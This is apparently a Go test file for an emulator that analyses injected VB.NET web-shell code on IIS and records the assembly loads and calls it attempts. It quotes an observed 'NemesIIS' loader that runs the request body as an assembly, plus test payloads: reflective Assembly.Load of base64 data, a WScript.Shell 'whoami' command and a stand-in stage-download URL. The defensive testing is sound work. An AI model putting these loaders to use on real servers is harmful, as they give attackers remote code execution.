package winshell

import (
	"crypto/sha256"
	"encoding/base64"
	"encoding/binary"
	"encoding/hex"
	"maps"
	"regexp"
	"slices"
	"strconv"
	"strings"
	"testing"
)

// observedLoader is the NemesIIS loader seen in the wild: it reads the request body into
// HttpContext.Items and loads it as an assembly, then creates its type D.
var observedLoader = []string{"Dim t=HttpContext.Current", "t.Items(0)=t.Request.BinaryRead(t.Request.ContentLength)",
	`System.Reflection.Assembly.Load(t.Items(0)).CreateInstance("D")`, "t.Response.End"}

// dotnetPE is mkPE with its CLR runtime header directory set: a .NET assembly to shell.Inspect.
func dotnetPE(machine uint16, extra string) []byte {
	b := mkPE(machine, "")
	binary.LittleEndian.PutUint32(b[0x80+24+112+14*8:], 0x2008)
	return append(b, extra...)
}

func injectBody(t testing.TB, body *InjectBody, form map[string]string, code ...string) InjectResponse {
	return Inject(InjectRequest{Host: testHost(t), Path: "/(S(ab12cd34ef56gh78))/x\u201c\u2028" + strings.Join(code, "\u2028") + "\u2028'" + webadminPath,
		Tools: tools, Body: body, Form: form})
}

var reBadImage = regexp.MustCompile(`^Could not load file or assembly '(\d+) bytes loaded from App_Web_([0-9a-z]+), Version=0\.0\.0\.0, Culture=neutral, PublicKeyToken=null' or one of its dependencies\. An attempt was made to load a program with an incorrect format\.$`)

// badImage reports whether err is the BadImageFormatException of a load of n bytes, naming the
// page's own assembly (the one the build wrote).
func badImage(t *testing.T, r InjectResponse, n string) {
	t.Helper()
	m := reBadImage.FindStringSubmatch(r.Error)
	if m == nil || m[1] != n {
		t.Fatalf("error %q, want BadImageFormatException of %s bytes", r.Error, n)
	}
	if !slices.ContainsFunc(slices.Collect(maps.Keys(r.Changes)), func(p string) bool { return strings.HasSuffix(p, `\App_Web_`+m[2]+".dll") }) {
		t.Errorf("App_Web_%s is not the page's assembly: %v", m[2], r.Changes)
	}
}

// With no body, BinaryRead gives an empty array, and .NET fails to load it: the page's 500.
func TestVBLoaderEmptyBody(t *testing.T) {
	for _, b := range []*InjectBody{nil, {Length: 4096}} { // none sent; declared, none arrived
		r := injectBody(t, b, nil, observedLoader...)
		badImage(t, r, "0")
		if !r.Injected || r.Class != "loader" || len(r.Unparsed) > 0 || r.Body != "" || !slices.Equal(r.Loads, []Load{{Source: "body"}}) {
			t.Errorf("body %+v: %+v", b, r)
		}
	}
}

// A .NET assembly in the body loads; its type's code is not run, so nothing is written.
func TestVBLoaderDotNet(t *testing.T) {
	r := injectBody(t, &InjectBody{Length: 4096, Read: 4096, Kind: "dotnet"}, nil, observedLoader...)
	if r.Error != "" || r.Class != "loader" || r.Body != "" || len(r.Unparsed) > 0 || !slices.Equal(r.Loads, []Load{{Source: "body", Size: 4096, OK: true}}) {
		t.Errorf("%+v", r)
	}
}

// A native program, a script or data is no assembly.
func TestVBLoaderNativePE(t *testing.T) {
	for _, kind := range []string{"pe", "elf", "script", ""} {
		r := injectBody(t, &InjectBody{Length: 4096, Read: 4096, Kind: kind}, nil, observedLoader...)
		badImage(t, r, "4096")
		if r.Class != "loader" || len(r.Loads) != 1 || r.Loads[0].OK {
			t.Errorf("%q: %+v", kind, r)
		}
	}
	// a body cut at the read cap gives what was read
	r := injectBody(t, &InjectBody{Length: 5 << 20, Read: 4 << 20, Kind: "pe"}, nil, observedLoader...)
	badImage(t, r, "4194304")
}

// The same in the frame the public tools send: the loader is the page type's initialiser.
func TestVBLoaderFramed(t *testing.T) {
	path := frame("/(X(A))", "f1", observedLoader...)
	r := Inject(InjectRequest{Host: testHost(t), Path: path, Tools: tools})
	badImage(t, r, "0")
	if r.Class != "loader" || len(r.Unparsed) > 0 || len(r.Loads) != 1 {
		t.Errorf("empty: %+v", r)
	}
	r = Inject(InjectRequest{Host: testHost(t), Path: path, Tools: tools, Body: &InjectBody{Length: 8192, Read: 8192, Kind: "dotnet"}})
	if r.Error != "" || r.Class != "loader" || len(r.Unparsed) > 0 || len(r.Loads) != 1 || !r.Loads[0].OK {
		t.Errorf("assembly: %+v", r)
	}
}

// A Catch that names BadImageFormatException, or a base of it, takes the failure.
func TestVBLoaderCatch(t *testing.T) {
	try := func(clause string) InjectResponse {
		return injectBody(t, nil, nil, "Try", observedLoader[0], observedLoader[1], observedLoader[2], clause+`:Response.Write("x")`, "End Try")
	}
	for _, c := range []string{"Catch ex As BadImageFormatException", "Catch ex As System.BadImageFormatException", "Catch e As SystemException", "Catch"} {
		if r := try(c); r.Error != "" || r.Body != "x" {
			t.Errorf("%s: %+v", c, r)
		}
	}
	if r := try("Catch e As IOException"); r.Error == "" || r.Body != "" {
		t.Errorf("IOException caught it: %+v", r)
	}
	r := injectBody(t, nil, nil, "Try", observedLoader[0], observedLoader[1], observedLoader[2], "Catch ex As Exception", "Response.Write(ex.Message)", "End Try")
	if r.Error != "" || !reBadImage.MatchString(r.Body) {
		t.Errorf("message: %+v", r)
	}
}

// Bytes the code decodes are inspected here: a .NET assembly loads, anything else fails.
func TestVBLoaderFromBase64(t *testing.T) {
	asm := dotnetPE(0x14c, "\x00http://198.51.100.7/stage4\x00")
	sum := sha256.Sum256(asm)
	for _, call := range []string{"Assembly.Load", "System.Reflection.Assembly.Load", "AppDomain.CurrentDomain.Load"} {
		code := call + `(Convert.FromBase64String(Request.Form("a"))).GetType("X").GetMethod("Y").Invoke(Nothing, Nothing)`
		r := injectBody(t, nil, map[string]string{"a": base64.StdEncoding.EncodeToString(asm)}, code)
		if r.Error != "" || r.Class != "loader" || len(r.Unparsed) > 0 || len(r.Loads) != 1 {
			t.Fatalf("%s: %+v", call, r)
		}
		l := r.Loads[0]
		if l.Source != "code" || l.Size != len(asm) || l.SHA256 != hex.EncodeToString(sum[:]) || !l.OK || l.Exe == nil || !l.Exe.DotNet ||
			!slices.Contains(l.Exe.URLs, "http://198.51.100.7/stage4") {
			t.Errorf("%s: load %+v", call, l)
		}
	}
	for name, data := range map[string][]byte{"junk": []byte("not an assembly"), "native": mkPE(0x8664, "")} {
		r := injectBody(t, nil, map[string]string{"a": base64.StdEncoding.EncodeToString(data)}, `Assembly.Load(Convert.FromBase64String(Request.Form("a")))`)
		badImage(t, r, strconv.Itoa(len(data)))
		if len(r.Loads) != 1 || r.Loads[0].Source != "code" || r.Loads[0].OK {
			t.Errorf("%s: %+v", name, r)
		}
	}
}

// The body's text reads through Encoding.GetString and a StreamReader; its bytes go nowhere else,
// and the stand-in the engine holds for them never reaches the reply.
func TestVBBodyText(t *testing.T) {
	body := &InjectBody{Length: 11, Read: 11, Text: "hello world"}
	for _, w := range []string{"Encoding.UTF8.GetString(Request.BinaryRead(Request.TotalBytes))",
		"System.Text.Encoding.ASCII.GetString(HttpContext.Current.Request.BinaryRead(HttpContext.Current.Request.ContentLength))",
		"New System.IO.StreamReader(HttpContext.Current.Request.InputStream).ReadToEnd()",
		"New StreamReader(Request.InputStream, Encoding.UTF8).ReadToEnd"} {
		if r := injectBody(t, body, nil, "Response.Write("+w+")"); r.Error != "" || r.Body != "hello world" || len(r.Unparsed) > 0 {
			t.Errorf("%s: %+v", w, r)
		}
	}
	r := injectBody(t, body, nil, `Response.Write(Request.ContentLength & "/" & Request.TotalBytes)`, "Dim b As Byte() = Request.BinaryRead(Request.TotalBytes)",
		"Response.Write(b)", `Response.Write("<" & Request.BinaryRead(4) & ">")`, `Response.AddHeader("X-B", b)`, `File.WriteAllText("C:\Windows\Temp\b", b)`,
		"Response.Write(Convert.ToBase64String(b))")
	if r.Body != "11/11" || len(r.Unparsed) != 5 || len(r.Headers) > 0 || len(r.Changes) > 1 { // the page's assembly only
		t.Errorf("bytes as text: %+v", r)
	}
	if strings.Contains(r.Body, "labrea") || strings.Contains(r.Body, "\x00") {
		t.Errorf("the stand-in leaked: %q", r.Body)
	}
	// no body: zero lengths and an empty text
	if r := injectBody(t, nil, nil, `Response.Write(Request.ContentLength & Request.TotalBytes & "|" & Encoding.UTF8.GetString(Request.BinaryRead(0)) & "|")`); r.Body != "00||" {
		t.Errorf("no body: %+v", r)
	}
}

// A variable or an Items slot carries the body to the load; a load past LoadsMax is not emulated;
// a command's class goes before the load's.
func TestVBLoaderForms(t *testing.T) {
	asm := &InjectBody{Length: 4096, Read: 4096, Kind: "dotnet"}
	r := injectBody(t, asm, nil, "Dim b As Byte() = Request.BinaryRead(Request.TotalBytes)", "Assembly.Load(b).EntryPoint.Invoke(Nothing, New Object() {})",
		`HttpContext.Current.Items("k") = b`, `AppDomain.CurrentDomain.Load(HttpContext.Current.Items("k"))`)
	if r.Error != "" || len(r.Unparsed) > 0 || len(r.Loads) != 2 || !r.Loads[0].OK || !r.Loads[1].OK {
		t.Errorf("variable and Items: %+v", r)
	}
	five := slices.Repeat([]string{"Assembly.Load(Request.BinaryRead(Request.TotalBytes))"}, LoadsMax+1)
	if r := injectBody(t, asm, nil, five...); len(r.Loads) != LoadsMax || len(r.Unparsed) != 1 || r.Error != "" {
		t.Errorf("past LoadsMax: %+v", r)
	}
	r = injectBody(t, asm, nil, "Assembly.Load(Request.BinaryRead(Request.TotalBytes))", `CreateObject("WScript.Shell").Exec("cmd /c whoami")`)
	if r.Class != "discover" || len(r.Loads) != 1 {
		t.Errorf("load then whoami: %+v", r)
	}
	// a tail that calls something is not read as a load's
	if r := injectBody(t, asm, nil, `Assembly.Load(Request.BinaryRead(Request.TotalBytes)).CreateInstance(Request.Form("x"))`); len(r.Loads) != 0 || len(r.Unparsed) != 1 {
		t.Errorf("call in the tail: %+v", r)
	}
}

// Any member chain after Assembly.Load is read: the load is recorded, and a call on what
// CreateInstance made is logged and gives Nothing. A member that is not emulated leaves the
// statement unparsed, but the load stays recorded.
func TestVBLoaderTail(t *testing.T) {
	asm := dotnetPE(0x8664, "lab-tail")
	sum := sha256.Sum256(asm)
	sha := hex.EncodeToString(sum[:])
	form := map[string]string{"a": base64.StdEncoding.EncodeToString(asm)}
	load := `Assembly.Load(Convert.FromBase64String(Request.Form("a")))`
	tails := map[string][]string{
		`.CreateInstance("U").Equals(HttpContext.Current)`: {"CreateInstance(U)", "U.Equals"},
		`.CreateInstance("U").Run()`:                       {"CreateInstance(U)", "U.Run"},
	}
	for tail, want := range tails {
		r := injectBody(t, nil, form, load+tail, `Response.Write("ok")`)
		var calls []string
		for _, v := range r.Invokes {
			if v.SHA256 != sha {
				t.Errorf("%s: call %s hash %s", tail, v.Call, v.SHA256)
			}
			calls = append(calls, v.Call)
		}
		if r.Error != "" || r.Class != "loader" || r.Body != "ok" || len(r.Unparsed) > 0 || len(r.Loads) != 1 || !r.Loads[0].OK || !slices.Equal(calls, want) {
			t.Errorf("%s: calls %q, %+v", tail, calls, r)
		}
	}
	r := injectBody(t, nil, form, load+`.GetType("A.B").GetMethods()`, `Response.Write("ok")`)
	if r.Error != "" || r.Class != "loader" || r.Body != "ok" || len(r.Unparsed) != 1 || len(r.Loads) != 1 || r.Loads[0].SHA256 != sha {
		t.Errorf("member not emulated: %+v", r)
	}
	// bytes that are no assembly fail to load, whatever the tail
	r = injectBody(t, nil, map[string]string{"a": base64.StdEncoding.EncodeToString([]byte("junk"))}, load+`.CreateInstance("U").Run()`)
	badImage(t, r, "4")
	if r.Class != "loader" || len(r.Loads) != 1 || len(r.Invokes) > 0 {
		t.Errorf("junk: %+v", r)
	}
}

func FuzzInjectLoader(f *testing.F) {
	for _, s := range []string{strings.Join(observedLoader, "\u2028"),
		"Dim b As Byte() = Request.BinaryRead(Request.TotalBytes)\u2028Assembly.Load(b).EntryPoint.Invoke(Nothing, Nothing)",
		`Response.Write(New StreamReader(Request.InputStream).ReadToEnd())`,
		`Assembly.Load(Convert.FromBase64String(Encoding.UTF8.GetString(Request.BinaryRead(Request.TotalBytes))))`} {
		f.Add(s, "dotnet", "aGVsbG8=")
	}
	f.Fuzz(func(t *testing.T, code, kind, text string) {
		injectBody(t, &InjectBody{Length: int64(len(text)), Read: len(text), Kind: kind, Text: text}, nil, code)
	})
}
